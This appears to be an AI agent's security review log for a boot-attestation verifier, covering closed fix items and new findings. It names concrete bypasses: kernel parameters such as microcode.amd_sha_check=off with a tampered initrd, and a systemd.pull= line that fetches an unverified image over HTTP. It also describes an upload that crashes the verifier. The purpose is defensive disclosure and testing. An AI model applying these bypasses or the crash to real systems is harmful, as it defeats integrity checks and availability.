- Disclosed, intended (not a defect): fc45-mokpolicy (a new round-4b vector) and the ff_matrix M1 row change from not_met to met_on_virtual_tpm on MB-2/K-1 - this is the M1 fix accepting a genuine MokPolicy boot; the overall verdict stays not_met and the five frozen genuine vectors are unchanged. Also by design: K-6 now fails honest weakening/troubleshooting kargs on EVERY distribution (per-mitigation =off, ibt=off, nointremap, acpi=off, any initcall_blacklist= name outside the 10 known-harmless ones), and IO-1 fails an identity-mapped AMD APU iGPU under amd_iommu=force_isolation on kernels <7.4 - both stated in the engineers' false_fail_risks.

**Per item:**

- DV-R02 (high, verdict): closed (evidence/fixes/round4b/prover/diff-verdict/r02_initcall_blacklist_off_protected-{pre-r4b,current}.txt: the reviewer's own script, verbatim, on both trees. Cases B (initcall_blacklist=kexec_core_sysctl_init, honest agent) and C2 (pci_iommu_init, root reports 6 DMA groups) were met_on_virtual_tpm on pre-r4b and are now not_met - K-4 fail (names the blocked initcall), IO-1 fail (iommu_prevented), K-6 fail on EVERY line including the general/unmarked entry; control A stays met. LOCAL path also not_met. variants-current.txt: pci_iommu_init / intel_iommu_init attacks now add IO-1 to the failing set. Mutations VB1,VB1b,VB2,VB3,BB10,BB11,BB16 killed (evidence/fixes/round4b/prover/mutations.txt).) K-6 now counts an initcall_blacklist= name on every line by an allowlist (measured.HARMLESS_INITCALLS), so an honest driver-workaround blacklist on another distribution fails too - deliberate, documented in false_fail_risks.
- DV-R04 (medium, verdict): closed (evidence/fixes/round4b/prover/diff-verdict/r04_k6_equivalents-{pre-r4b,current}.txt and sk_offline_checks-{pre-r4b,current}.txt: every PID-1 argv spelling (--unit x, --confirm-spawn, --crash-shell, unique prefixes --confirm/--un, separate-argument form, --service-watchdogs 0) was met_on_virtual_tpm/K-6 PASS on pre-r4b and is now not_met/K-6 FAIL; off-protected control still PASS. container= and *CREDENTIALS_DIRECTORY= counted (test_dv_r04). Live container=x (verdict engineer, evidence/fixes/round4b/verdict/live/live-fix4b-vd.txt, VIRTUAL): 'Detected virtualization container-other', root not found, password-less dracut emergency shell - read and consistent. Mutations VB5,VB6,VB7,VB7b killed.) The kernel hands these words to init exactly as spelled; I confirmed the mechanism against the fetched systemd v262 and init/main.c unknown_bootoption() sources in /srv/tgos-lab/r4b-verdict/src.
- DV-R04b (medium, verdict): closed (evidence/fixes/round4b/prover/diff-verdict/{r04_k6_equivalents,r04b_k6_more}-{pre-r4b,current}.txt: noefi, nopti, pti=off, every per-mitigation =off, the combined one-line form, norandmaps and sysctl.kernel.randomize_va_space=0 flipped met->not_met; honest values (mitigations=auto, spectre_v2=retpoline, ...) and the lsm=without-yama case unchanged. I re-enumerated the kernel's switches independently from /srv/tgos-lab/r4b-verdict/src (bugs.c/pti.c/cpu.c early_param tables and mitigations_parse_global_opt's strncmp prefix match) - the table matches. Hidden-value evasions (rodata=off rodata=x, efi=no_disable_early_pci_dma,disable_early_pci_dma, mitigations=off mitigations=auto) now counted (every occurrence). Mutations VB8-VB23 (16) killed.) 
- DV-R05 (low, verdict): closed (evidence/fixes/round4b/prover/diff-verdict/r05_pm2_attester_crash-{pre-r4b,current}.txt: list/dict pid raised TypeError on pre-r4b, now gives PM-2 FAIL. diff-verdict/sk_offline_checks: the two reviewer junk cases return a result instead of raising. pm2_junk_http-current.txt through the REAL HTTP handler: HTTP 400 became HTTP 200 signed not_met. d008_end_to_end-current.txt part 4: 10 attester-junk shapes all give a result, part 2/3 all OK. Mutations VB24-VB30 killed.) 
- DV-R08 (low, verdict): closed (evidence/fixes/round4b/prover/diff-verdict/r08_amd_igpu_exemption_premise-{pre-r4b,current}.txt: detail text corrected (amd_iommu_def_domain_type, PASID-capable; 'quirks_force_identity_mapping' gone for <=7.4). I verified the premise against the fetched sources myself: quirks_force_identity_mapping is absent in linux-v7.3.5 and linux-7.3.y (grep -c = 0) and present only in v7.4-rc1/v7.4-rc6 (=2), and commit bf5bdfd1f8d4 forces identity for the APU GPU unconditionally. test_dv_r08 (6 releases x local/remote) passes. Mutations VB31,VB32,VB33 killed.) Deliberate deviation from the brief ('skip the exemption on force_isolation lines'): the engineer keeps it for kernels >=7.4, which is technically correct (7.4 identity-maps the APU GPU whatever force_isolation says) and avoids a false IO-1 fail on honest AMD APUs after TGOS moves to 7.4. Lead sign-off still needed, as the engineer flagged; the lab has no AMD hardware, so this is source-checked only.
- P-MM (low, verdict): closed (evidence/fixes/round4b/prover/falsefail/ff3_4_genuine_mokmanager-current.txt vs round4/prover: MB-2/K-1 PASS detail on the genuine fc45-mokmanager boot now reads shim #31 -> MokManager #37 -> GRUB 2.12-81 #38 -> kernel #104 (round 4 named #37 GRUB). test_p_mm_*. Mutation VB34 killed.) 
- FF3-6 rest (low, verdict): closed (evidence/fixes/round4b/prover/{anchor/anchor_matrix,prover3/prover3_independent,falsefail/ff_matrix,falsefail/ff_remediation,sk-falsefail/sk_ff6_pcr4_prefix}-current.txt vs round4/prover: the MB-2 prefix is now neutral ('the boot path is not the one TGOS accepts for PCR 8's GRUB kernel load (shim -> [a listed MokManager] -> an allowlisted GRUB -> one kernel): ...'); the old 'extended after a boot GRUB did not run' framing is gone on pre-shim/MokManager/rollback problems. Mutation VB35 killed.) 
- FF3-8 rest (low, verdict): closed (test_ff3_8_sb2_* in the suite (1221 passed); mutation VB36 (SB-2 does not disclose) and VB37 (no fallback when measured.device_authority_warning missing/raises) both killed. SB-2 is WARN naming the SPDM device authority, verdict unchanged.) Not exercised by the round-4 battery (no SPDM vector there); covered by the new unit test and the two mutations.
- P-MUT V16/V23/V24/V29 (verdict): closed (evidence/fixes/round4b/prover/mutations.txt: my independent re-expression of all four round-4 survivors - V16 (K-9 dmesg_restrict>=1), V23 (MB-2/K-1 use measured.boot_problem_remediation), V24 (K-6 UNKNOWN with no measured cmdline), V29 (PM-2 requires lock active) - all KILLED by test_p_mut_v16/v23/v24/v29_*.) 
- DV-R01 wording (nit, verdict): closed (evidence/fixes/round4b/prover/diff-verdict/r01_measured_sysctl_downgrade-{pre-r4b,current}.txt and d008_end_to_end-current.txt: PM-2 PASS now says 'the measured sysctl values are unchanged since boot (as measured; see K-9 for TGOS's baseline)'; 'every measured sysctl in force' is gone. K-9 stays informational (lead decision D-006/D-009). Mutation VB38 killed.) 
- DS-1 (medium, protocol): closed (evidence/fixes/round4b/prover/diff-system/s1_live.txt (my own verifier 8091): the reviewer's 1 MiB crafted session body is refused in 0.00 s and a concurrent /healthz is answered in 0.00 s - no stall (pre-r4 was ~10 s with /healthz frozen); 4 at once 0.01 s; 256 KiB evidence 0.00 s; verifier CPU 0.1 s. diff-system/ds1_cpu_inprocess-current.txt: json_body_problem linear, GIL stall <=0.01 s; differential over 16,012 bodies x 3 limit sets: 0 differences on valid JSON, 0 unsafe. diff-system/s5_honest_limits-current.txt: genuine evidence, up to 2048 IOMMU groups and a 16-cert ek_chain all PASS. Mutations PB1 (round-4 regex), PB2 (no re.DOTALL), PB2b killed.) 
- P-SESS (medium, protocol): closed (evidence/fixes/round4b/prover/diff-system/session_cap_lockout-{pre-r4b,current}.txt: one address still fills 1024 slots on the pre-r4b tree; on the fixed tree the protocol engineer's own run (evidence/fixes/round4b/protocol/psess_live.txt, private netns, real non-loopback addresses) shows the attacker stops at 64 with HTTP 429 and an honest address is served, 18/18 NAT attestations served, all loopback counted as one client. 13 new unit tests; mutations PB3-PB16 killed. Live VM fix4b-protocol (VIRTUAL, nat_attest_live.txt) consistent.) Residuals are by design and documented: 16 addresses together still fill the session table, 2 take every connection slot, clients behind one NAT share its limits, and CPU is not rate-limited per address - a public verifier needs a reverse proxy with its own limits. These are stated in the engineer's not_closed and the proposed threat-model text.
- DV-R07 (medium, protocol): closed (packaging/dashboard/tgos-status.service now After=local-fs.target tpm2.target plymouth-quit.service plymouth-quit-wait.service (ordering only). test_the_boot_snapshot_waits_for_the_splash_without_depending_on_plymouth passes; mutations DP1 (no ordering), DP2 (only quit-wait, void when masked), DP3 (Wants= pulls plymouth in), DP4 (Before= a unit the splash-end waits for) all killed. Live Fedora-45 VM with the image's units + plymouth (evidence/fixes/round4b/protocol/dvr07_live.txt, VIRTUAL): old unit snapshot not_met 3/3, new unit met_on_virtual_tpm 3/3, no hang without/with disabled plymouth; systemd-analyze verify finds no ordering cycle in the tgos:dev2 boot transaction.) Not proven on a booted TGOS 0.1.2 image (lab rules forbid building/booting one); proven in a Fedora-45 VM with the image's protected-mode units and statically against localhost/tgos:dev2. The lead's 0.1.2 run should confirm.
- M1 (low, bootpath): closed (evidence/fixes/round4b/prover/genuine_vectors.txt: fc45-mokpolicy flips MB-2 and K-1 fail->pass on the fixed tree (verdict stays not_met, = fc45-generic). falsefail/ff_matrix-current.txt row M1 not_met->met_on_virtual_tpm (the reviewer's synthetic MokPolicy on the genuine protected boot). test_m1_* incl. the 9 OFF_GRAMMAR guard cases (anything else in PCR 14 stays rejected) and MokSBState-relabel defence. Mutations BB1-BB9b (MokPolicy grammar, shim-build gating, digest, MokSBState placement, loader validation) all killed.) MokPolicy directly after MokListTrusted is accepted only for an allowlisted shim build whose own MOK table logs it there (data/reference/shim-allowlist.json pcr14_log) and only for the digest of 0x00/0x01; it is reported, never credited (PCR 14 is outside the IMA seal).
- DV-R02 support (bootpath): closed (evidence/fixes/round4b/bootpath/initcall_classification.txt (read and cross-checked): completeness True for IOMMU/LSM/kexec/keyring/TPM/BPF objects; the five IMA-dependency initcalls (crypto_sha256/sha1/ecdh/cryptomgr/acpi_init) now in `disables`, proven on real Fedora-7.2.11 boots. test_dvr02_* parametrised over INITCALLS incl. crypto_sha256_mod_init and some_unknown_driver_init count on every line; AF_ALG mitigations stay harmless. Mutations BB10-BB16, BB21 killed.) Live initcall boots used Fedora 45's 7.2.11 kernel (lab rules allow no TGOS VM); for the TGOS kernel the names/source lines are proven from System.map + v7.3.5, not by a boot.
- IMA mem (low, bootpath): closed (test_parsed_ima_entries_are_compact_and_say_the_same (<450 bytes/entry, fields/names/digests unchanged) and test_legacy_ima_entries_keep_their_fields pass in the suite; mutations BB18 (no slots), BB19 (no shared template name), BB20 (legacy split) all killed. ImaEntry uses dataclass slots + a shared template-name object + derived `fields`.) I did not independently re-measure tracemalloc bytes; the gain is asserted by the test and the test is shown load-bearing by the mutations.
- DS-2 (nit, bootpath): closed (The DS-2 guard test now loads the script from a private tmp_path copy with a bytecode-writing control; mutation IR1 (loader no longer suppresses bytecode) KILLED after I corrected the anchor indentation (evidence/fixes/round4b/prover/mutations.txt footer). image/files holds no __pycache__.) 
- PROTO-1 memory bound (new finding, protocol): closed (serve() calls give_freed_bodies_back() (mallopt M_MMAP_THRESHOLD). test_the_memory_of_freed_request_bodies_goes_back_to_the_kernel passes; mutation PB10 (freed bodies stay in glibc arenas) and PB14 killed. Engineer's measurement evidence/fixes/round4b/protocol/psess_memory.txt (~40 MiB idle vs round-4 ~160 MiB).) glibc-only (no-op elsewhere); not independently re-measured for peak RSS, but the regression test is load-bearing per PB10.

## Review diff4b-policy

Seven findings, each reproduced by a script. One critical, one high, four medium, one low. The folder also holds the negative results: C:\Users\user\Claude Code\Trusted Gaming Linux\evidence\fixes\round4b\review\diff4b-policy

**Bypass side**
- D4BP-1 (critical): microcode.amd_sha_check=off is not counted by K-6. It disables the kernel's check of AMD microcode loaded from the unverified initrd, and the verdict stays met_on_virtual_tpm.
- D4BP-5 (medium): dis_ucode_ldr and microcode=dis_ucode_ldr have the same cause. These words are in neither kernel parameter table, which is all the round-4b review read.
- D4BP-6 (medium): systemd.pull= passes on the protected line.
- D4BP-7 (low): noapic, nosmp, maxcpus=0 and page_poison=1 are exact equivalents of words K-6 counts.

**False-fail side**
- D4BP-2 (high): the AMD iGPU exemption kept for Linux 7.4 does nothing on TGOS, because the image's hardening script turns the same identity group into a PM-2 failure. It is latent until TGOS ships a 7.4 kernel. The lead needs this for the open DV-R08 decision.
- D4BP-4 (medium, new in round 4b): kvm.nx_huge_pages=force, a hardening value, is reported as switching the mitigation off.

**Availability**
- D4BP-3 (medium, new in round 4b): one 29 MiB evidence upload OOM-kills the verifier at its documented 2 GiB limit. The pre-round-4b tree survives the same request.

**What held**
- Regressions: across 400,000 random lines, no line that failed before round 4b passes now.
- PCR 14 / MokPolicy: 262,800 relabelled or appended variants of three genuine logs. Starting from the boot with shim validation off, none is accepted. From the other two, only the normal sequence, or that plus one MokPolicy of 0x00 or 0x01, is accepted.
- Robustness: no exception in 100,000 junk runtime reports or 60,000 random byte lines.
- Honest words: 129 hardware, NVIDIA, Bazzite and hardening words on both kinds of line, including console= and the harmless initcall_blacklist values. Only kvm.nx_huge_pages=force fails.
- From source reading I found no init argv spelling, mitigations= form, randomize_va_space form or initcall_blacklist name that gets past the new rules, and no way around the K-4 kexec rule.

**Limits**
- All TPM results are VIRTUAL. I used no live VM and no AMD hardware.
- The microcode findings rest on the TGOS kernel's machine code and the real Verifier. A web check of the AMD background failed because of a usage limit.
- I changed nothing in src/, tests/, image/ or lab/, and removed my own verifier unit and state.

### D4BP-1 (critical): K-6 does not count microcode.amd_sha_check=off, which switches off the kernel's check of AMD CPU microcode taken from the unverified initrd

**Skeptic:** CONFIRMED (high)

**Scenario:** The TGOS kernel takes AMD microcode from the initrd (kernel/x86/microcode/AuthenticAMD.bin). Only patches whose SHA-256 is in its built-in list are accepted (verify_sha256_digest, phashes[]). The single word microcode.amd_sha_check=off sets sha_check=0, so any patch passes. The kernel itself prints 'It is a very very bad idea to disable the blobs SHA check!' and taints itself with TAINT_CPU_OUT_OF_SPEC, the same taint as clearcpuid=/setcpuid=, which K-6 counts.

Root prepends an early cpio to the initrd (PCR 9 only hashes it; nothing compares it with a reference) and adds the word. Result from the real Verifier with a changed initrd digest plus the word: met_on_virtual_tpm, with K-1, K-2, K-3, K-6 and MB-2 all pass. This holds on the protected line and on a line without tgos.mode=protected. 'offline' works too, because the kernel compares only the prefix 'off'.

Why it was missed: the round-4b parameter review read the __setup and kernel_param tables. This word is in neither; it is looked up with the x86 word parser. Of the x86 words the kernel looks up, K-6 misses only the microcode loader's among those that weaken something.

Limits:
- Proven from the TGOS kernel's machine code and the real Verifier, not on AMD hardware (the lab host is Intel).
- The kernel applies the check only to AMD families 17h-1Ah whose running microcode revision is not newer than a built-in cutoff, so it matters on machines with older firmware microcode. That AMD's own patch signature check is breakable there (the 'EntrySign' issue) is my background knowledge; I could not look it up in this run.
- The gap predates round 4b.
- Booting an older signed kernel is a separate, already documented residual (BYOVK).

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p1b_amd_microcode_chain.py   -> p1b_amd_microcode_chain.txt (changed initrd + word: met_on_virtual_tpm; control clearcpuid=smep: not_met)
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p1_x86_words_not_counted.py   -> p1_x86_words_not_counted.txt
bash p1_kernel_proof.sh   -> p1_kernel_proof.txt (load_ucode_amd_bsp, verify_sha256_digest, find_blobs_in_containers -> find_microcode_in_initrd)
python3 x86_words_in_vmlinux.py   -> x86_words_in_vmlinux.txt (every word the TGOS kernel looks up outside its tables)

**Suggested fix:** In src/tgos/policy/cmdline.py k6_findings(), gate on every line any word of cmd.x86_words() that starts with 'microcode.amd_sha_check=off'. Use a prefix match, every occurrence, and the x86 word view, so that quoting and '--' do not hide it. No honest line needs it. Add a test through the real Verifier, plus a test that compares K-6's x86 words with a fixture generated by x86_words_in_vmlinux.py, so that a word outside the tables cannot be missed again.

**Skeptic's reasoning:** CONFIRMED, severity critical -> high. Evidence paths in all seven verdicts are relative to evidence/fixes/round4b/skeptic/diff4b-policy/.

Re-run: identical to the reviewer's output (rerun/p1b_amd_microcode_chain-current.txt, rerun/p1_kernel_proof.txt). A changed initrd plus the word gives met_on_virtual_tpm on both kinds of line. The pre-round-4b tree gives the same, so the gap is pre-existing.

Checked independently (s1_kernel_facts.txt, v7.3.5 source, and the same vmlinuz hash as in localhost/tgos:dev2):
- The word sets sha_check=false. The buffer keeps 3 characters, so 'offline' works too. verify_sha256_digest() then accepts any patch.
- Late loading is not built in and there is no built-in firmware, so the unverified initrd is the only microcode source.
- The introducing commit 50cef76d5cb0 (January 2025) calls the switch 'highly NOT recommended'.

What the reviewer could not look up: EntrySign is CVE-2024-36347 / CVE-2024-56161 and affects Zen 1-5. A complete fix needs a firmware update, and Google published a tool that edits and re-signs patches (https://ubuntu.com/security/vulnerabilities/entrysign, https://openwall.com/lists/oss-security/2025/03/06/2). On a Zen machine without that update, the word removes the only barrier left.

No other check reacts. K-2 reads only taint bit 13, so an honest agent that reports tainted=4 is still met (s1_byovk_alternative.txt).

Why not critical:
1. It affects only AMD family 17h-1Ah whose running microcode is at or below the kernel's cutoff. Intel and updated AMD boards are unaffected.
2. The attacker must also write a useful forged patch. This is proven from code only, not on hardware. The lab cannot show it, because the loader is off under a hypervisor and hiding the hypervisor is forbidden.
3. The same attack needs no word with an older well-known-signed kernel. v6.12 and v6.13 have no SHA check, and 'another signed kernel + changed initrd + genuine line' is met today (s1_byovk_alternative.txt). That is the documented [OPEN] BYOVK row, docs/threat-model.md:154.
4. F1, where every K-6 word was ignored on every machine, was rated high.

I keep high rather than medium (as DV-R04b) because forged microcode controls the CPU below the kernel; it does not only leak data. The proposed fix is right: x86 word view, prefix match, every occurrence. No honest line needs the word.

### D4BP-2 (high): The AMD iGPU exemption kept for Linux 7.4 and newer does not help on TGOS: PM-2 fails on the same identity group

**Skeptic:** CONFIRMED (medium)

**Scenario:** DV-R08 deliberately deviates from the brief so that honest AMD APUs keep passing once TGOS moves to Linux 7.4, which puts an APU's integrated GPU into an identity domain even with amd_iommu=force_isolation. IO-1 does exempt it.

The image's tgos-protected-hardening has no such exemption. Any identity group becomes a problem (line 158), the result file says 'degraded' and the script exits 1, so the oneshot unit fails. PM-2 counts in the verdict and fails on both facts.

Honest AMD APU, TGOS's own protected line, kernel 7.4: IO-1 pass, PM-2 fail, not_met, both remotely and in local status. The remediation ('Reboot into Protected Gaming Mode ...') cannot fix it. With 7.3.5 and a translated iGPU the same machine is met. Another distribution without the marker would pass, because PM-2 is n/a there. Every AMD processor with integrated graphics is affected.

Limits:
- This is latent until TGOS ships a 7.4 kernel; 7.4-rc6 sources exist today.
- The hardening script ran unmodified, but on a modelled /sys tree in a private namespace.
- The 7.4 behaviour comes from the kernel source the verdict engineer fetched, not from AMD hardware.

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
bash p3_amd_apu_hardening.sh $PWD   -> p3_amd_apu_hardening.txt, p3_hardening-{translated,igpu-identity}.json (runs the image's unmodified script)
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p3_amd_apu_74_pm2.py   -> p3_amd_apu_74_pm2.txt (7.3.5: met_on_virtual_tpm; 7.4: not_met failing=['PM-2'] with IO-1 pass, also in local mode)

**Suggested fix:** In image/files/usr/libexec/tgos/tgos-protected-hardening, keep recording identity_groups but stop turning them into a problem: drop line 158's problems+=. IO-1 already judges identity groups at status and attestation time, with the exemption. PM-2 should rest on the type lock, the units and the sysctls. Alternatively apply the same iGPU rule in the script, but the GPU driver is not bound that early. Add a test that feeds the script's result for an exempted iGPU group to evaluate() and expects IO-1 and PM-2 to agree. If the lead follows the brief literally instead, remove the >= 7.4 branch, because it has no effect on TGOS.

**Skeptic's reasoning:** CONFIRMED as a latent defect, severity high -> medium.

Re-run: identical to the reviewer's output (rerun/p3_amd_apu_hardening.txt, rerun/p3_amd_apu_74_pm2-current.txt). The image's unmodified script on a modelled 7.4 APU reports 'degraded' and exits 1. IO-1 passes and PM-2 fails on both facts, remotely and locally. The remediation text cannot fix it.

The premise holds in the v7.4-rc6 source: amd_iommu_def_domain_type() returns identity for an APU's GPU without looking at force_isolation.

Why lower:
1. No current TGOS machine is affected. The shipped 7.3.5-ogc3.1 machine code has no 0x1002 vendor comparison, and quirks_force_identity_mapping first appears in v7.4-rc1 (s2_kernel_facts.txt).
2. The base image is pinned by digest in image/Containerfile, so a 7.4 kernel arrives only with a deliberate new build.
3. Round 4b broke nothing here. The hardening script is byte-identical to the snapshot, and the pre-round-4b tree gives the same PM-2 failure (rerun/p3_amd_apu_74_pm2-pre-r4b.txt). What is wrong is that DV-R08's '>= 7.4' branch claims to keep honest APUs passing and does not do so on TGOS.

Once TGOS moves to a 7.4 base, this would hit every AMD machine with an enabled integrated GPU, and it would then be high. Fix script line 158 (keep recording identity_groups, stop treating them as a problem) before the base is re-pinned, and add the IO-1/PM-2 agreement test. All evidence is modelled; there is no AMD hardware in the lab.

### D4BP-3 (medium): Regression: one evidence upload with an over-long measured line OOM-kills the verifier under its documented 2 GiB limit

**Skeptic:** CONFIRMED (medium)

**Scenario:** A client with a TPM the verifier trusts extends an 11 MiB 'kernel line' into PCR 8, logged as GRUB logs one. The evidence body is 29.4 MiB, below the 32 MiB limit.

The line is only marked malformed. It is still split into about 5.8 million words, and round 4b added several more per-word copies: KernelCmdline.words, spelled(), the word lists in k6_findings(), cpu_mitigation_findings() and others.

Peak memory of that one appraisal:
- before round 4b: 1,140 MiB, 10.6 s CPU
- now: 2,520 MiB, 20.6 s CPU

Against `tgos verifier` run with lab/verifier-start.sh's limits (MemoryMax=2G, MemorySwapMax=0), the pre-round-4b tree answered 200 with a signed not_met. The current tree was killed by the OOM killer and restarted, and another client's open session was lost. Repeating one request keeps the verifier down.

The documented 0.8 GiB worst case did not hold before round 4b either. ima_seal_params() got a length limit in this round; K-6 did not.

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p6b_one_request_oom.py /srv/tgos-lab/repo   (own unit tgos-verifier-d4bp, port 8093)
Counterfactual: PYTHONPATH=/srv/tgos-lab/snap/pre-r4b-20261204/src python3 -B p6b_one_request_oom.py /srv/tgos-lab/snap/pre-r4b-20261204
Both -> p6b_one_request_oom.txt. The only other difference from the lab unit is --qualified-signer-check report, needed for the simulated TPM.
In-process numbers: p6_long_line_cpu.py 11 a -> p6_long_line_cpu.txt

**Suggested fix:** In src/tgos/policy/cmdline.py parse(), tokenise only a bounded prefix once the line exceeds what the kernel keeps, for example 4 x X86_COMMAND_LINE_SIZE as ima_seal_params() does. Also cap raw/data, which go into the signed result (11 MiB now). Such a line is already malformed and fails MB-2, K-2, K-3, K-4, IO-1 and K-6, so nothing can start passing. Build the per-word list once per line instead of in every helper. Add a test with a memory or time bound, and correct the worst-case statement in lab/verifier-start.sh.

**Skeptic's reasoning:** CONFIRMED, medium, and easier to reach than reported: the client needs no TPM at all.

My test started the verifier with each tree's own lab/verifier-start.sh, using my own unit, port and state. All options were at their defaults, so the qualified-signer check was enforced. The client had only software keys and an EK certificate from a CA the verifier does not know ('EK chain ok=False').

Results (s3_oom_one.txt, s3_oom_more.txt):
- Current tree, one 29.4 MiB upload: the OOM killer ended the verifier after 18.7 s, systemd restarted it, and another client's open session was lost.
- Pre-round-4b tree, the same upload: HTTP 200 with not_met, peak 1.05 GiB.
- Current tree, two 13.4 MiB uploads at once: killed as well.
- Pre-round-4b tree, two 29.4 MiB uploads at once: both answered, although memory touched the 2 GiB limit.
- Current tree, one 21.4 MiB upload: survived at 1.7 GiB.

So it is a real regression, and the precondition 'a TPM the verifier trusts' can be dropped. The 0.8 GiB worst case in lab/verifier-start.sh was already wrong before round 4b.

Medium matches PROTO-1 and DS-1. Only the availability of the development verifier is affected, nothing starts passing, and it restarts in about 2 s, but repeated requests would keep it down.

The proposed fix is sound: tokenise only a bounded prefix of an over-long line, which is already malformed and fails MB-2, K-2, K-3, K-4, IO-1 and K-6. The same bound should also limit the CPU cost the diff4b-system lens measured on long lines; I did not test that.

### D4BP-4 (medium): Regression, false fail: K-6 counts the hardening value kvm.nx_huge_pages=force as 'switches the mitigation off'

**Skeptic:** CONFIRMED (low)

**Scenario:** The new rule in cmdline.py (_OTHER_OFF, line 702) uses `v.lower() in ('off','never') or kstrtobool(v) is False`. kstrtobool('force') is False because the word starts with 'f'.

The kernel compares 'off', 'force', 'auto' and 'never' before it ever calls kstrtobool(), and 'force' means the mitigation is always on (Linux v7.3.5 arch/x86/kvm/mmu/mmu.c set_nx_huge_pages()).

A user who hardens KVM with kvm.nx_huge_pages=force is now not_met on the protected line and on any other line. The detail states the opposite of what the word does, and the remediation tells the user to delete it. The pre-round-4b tree accepts the line. The test's honest list has only 'auto'. Of 129 honest and hardening words tried on both kinds of line, this is the only one that fails.

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p2_honest_words.py   -> p2_honest_words.txt (current tree: FALSE FAIL on both lines)
The same script with PYTHONPATH=/srv/tgos-lab/snap/pre-r4b-20261204/src does not report this word.
Kernel parser: /srv/tgos-lab/r4b-verdict/src/linux-v7.3.5_arch_x86_kvm_mmu_mmu.c, set_nx_huge_pages()

**Suggested fix:** Read the value in the kernel's order: counted if v.lower() in ('off','never'), never counted for 'force' and 'auto', and only for other values if kstrtobool(v) is False. Add kvm.nx_huge_pages=force and =on to HONEST_VALUES in tests/test_verdict_r4b.py.

**Skeptic's reasoning:** CONFIRMED regression, severity medium -> low.

I compared K-6 with a port of the kernel's set_nx_huge_pages() (v7.3.5) for 19 values. 'force' is the only value where the current tree says the opposite of the kernel (s4_nx_huge_pages.txt). The kernel documentation says 'force: Always deploy workaround'.

Real Verifier: both the protected and the other line become not_met, and the detail says the word 'switches KVM's iTLB multihit mitigation off'. The pre-round-4b tree accepts the line. The reviewer's 129-word sweep reproduces, with this as the only failing word (rerun/p2_honest_words-current.txt).

The word is real but uncommon. It is in Kicksecure's defaults and in a hardening block quoted on the Fedora forum (https://discussion.fedoraproject.org/t/setting-some-hardening-kargs-for-all-fedora-variants/108866). That whole block fails only because of this word.

Low follows the precedent of FF3-3 and FF3-7, harmless words that failed. Few gaming machines carry it, it matters only for KVM hosts, and deleting it restores the verdict. It still has to be fixed: it breaks the round's rule that no honest configuration may start failing, and the remediation tells the user to remove a protection.

Note for the fix: exempt 'force' and 'auto' case-sensitively. The kernel compares them exactly and reads 'FORCE' or 'Force' as off through kstrtobool(), so those spellings must stay counted.

### D4BP-5 (medium): K-6 does not count dis_ucode_ldr / microcode=dis_ucode_ldr, which leaves CPU mitigations at 'Vulnerable: No microcode'

**Skeptic:** CONFIRMED (low)

**Scenario:** DV-R04b set out to count every equivalent of mitigations=off that the TGOS kernel accepts. The old word dis_ucode_ldr and the list element microcode=...,dis_ucode_ldr stop the kernel from loading any CPU microcode update.

On a CPU whose firmware microcode lacks the fix, the kernel then reports 'Vulnerable: No microcode' for GDS, SRBDS, RFDS, TSA and SRSO, and 'Clear CPU buffers attempted, no microcode' for MDS, TAA and MMIO (strings in bugs.c). K-6 counts spec_rstack_overflow=microcode precisely because the kernel reports 'Vulnerable: Microcode, no safe RET', so by the same criterion this switch belongs in the list.

Real Verifier: met_on_virtual_tpm on the protected line and on a line without the marker. Like D4BP-1, these words are read by the x86 word parser and are in no parameter table. The gap predates round 4b. The effect depends on how old the firmware's microcode is.

**Repro:** cd /srv/tgos-lab/repo/evidence/fixes/round4b/review/diff4b-policy
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p1_x86_words_not_counted.py   -> p1_x86_words_not_counted.txt
PYTHONPATH=/srv/tgos-lab/repo/src python3 -B p5_equivalents_not_counted.py   -> p5_equivalents_not_counted.txt
Kernel code and state strings: p1_kernel_proof.txt (load_ucode_bsp, bugs.c)

**Suggested fix:** In cpu_mitigation_findings(), count the x86 word dis_ucode_ldr, and microcode= when one of its comma elements is exactly dis_ucode_ldr, on every line and every occurrence. Leave microcode=force_minrev uncounted. State in false_fail_risks that overclocking setups which block microcode updates will fail on purpose.

**Skeptic's reasoning:** CONFIRMED, severity medium -> low.

Re-run: identical. dis_ucode_ldr, microcode=dis_ucode_ldr and microcode=force_minrev,dis_ucode_ldr all give met_on_virtual_tpm with K-6 pass on both kinds of line (rerun/p1_x86_words_not_counted-current.txt). The pre-round-4b tree gives the same.

The kernel side holds. early_parse_cmdline() reads both forms (s1_kernel_facts.txt), and bugs.c then selects the UCODE_NEEDED states when the firmware's microcode lacks the fix. The word has an effect on TGOS, because the image's initramfs starts with an early cpio holding AuthenticAMD.bin and GenuineIntel.bin.

Why low:
1. Root gets the same state with no word at all by leaving that early cpio out of the initrd. The initrd digest is compared with nothing, and 'changed initrd, genuine line' is met (rerun/p1b_amd_microcode_chain-current.txt). Counting the word therefore does not stop an attacker; it only catches a user who set it. That differs from mitigations=off and from D4BP-1, where the kernel itself still enforces something until the word is added.
2. It has no effect on machines whose firmware microcode is current.
3. It is not one of the per-mitigation switches DV-R04b listed, so it is a new candidate, not an unfinished item.

Counting it is consistent with counting spec_rstack_overflow=microcode and cheap to do together with D4BP-1. If the lead counts it, false_fail_risks should name users who block microcode updates on purpose.

### D4BP-6 (medium): On the protected line K-6 does not count systemd.pull= / rd.systemd.pull=, which installs an unverified image over /usr or /etc at boot

**Skeptic:** CONFIRMED (low)

**Scenario:** The protected-only list (UNIT_CONTROL) is meant to cover words that decide 'which /usr they run from'. It counts mount.usr=, systemd.mount_extra= and systemd.set_credential=. The same directive given as a credential (systemd.set_credential=import.pull:...) is counted; the direct word is not.

The TGOS 0.1.1 image ships systemd-import-generator. With systemd.pull=tar,sysext,verify=no,runtime=yes:x:http://... on the line it generates a service that downloads the tarball without verification and runs before systemd-sysext.service. That service is enabled in the image and merges the image over /usr. The confext form does the same for /etc. An extension can replace or mask TGOS's enforcement units and scripts.

Real Verifier, protected line with the word and honest PM-2 facts: met_on_virtual_tpm, K-6, PM-1 and PM-2 pass.

Limits:
- I ran the image's generator, not the download or the merge.
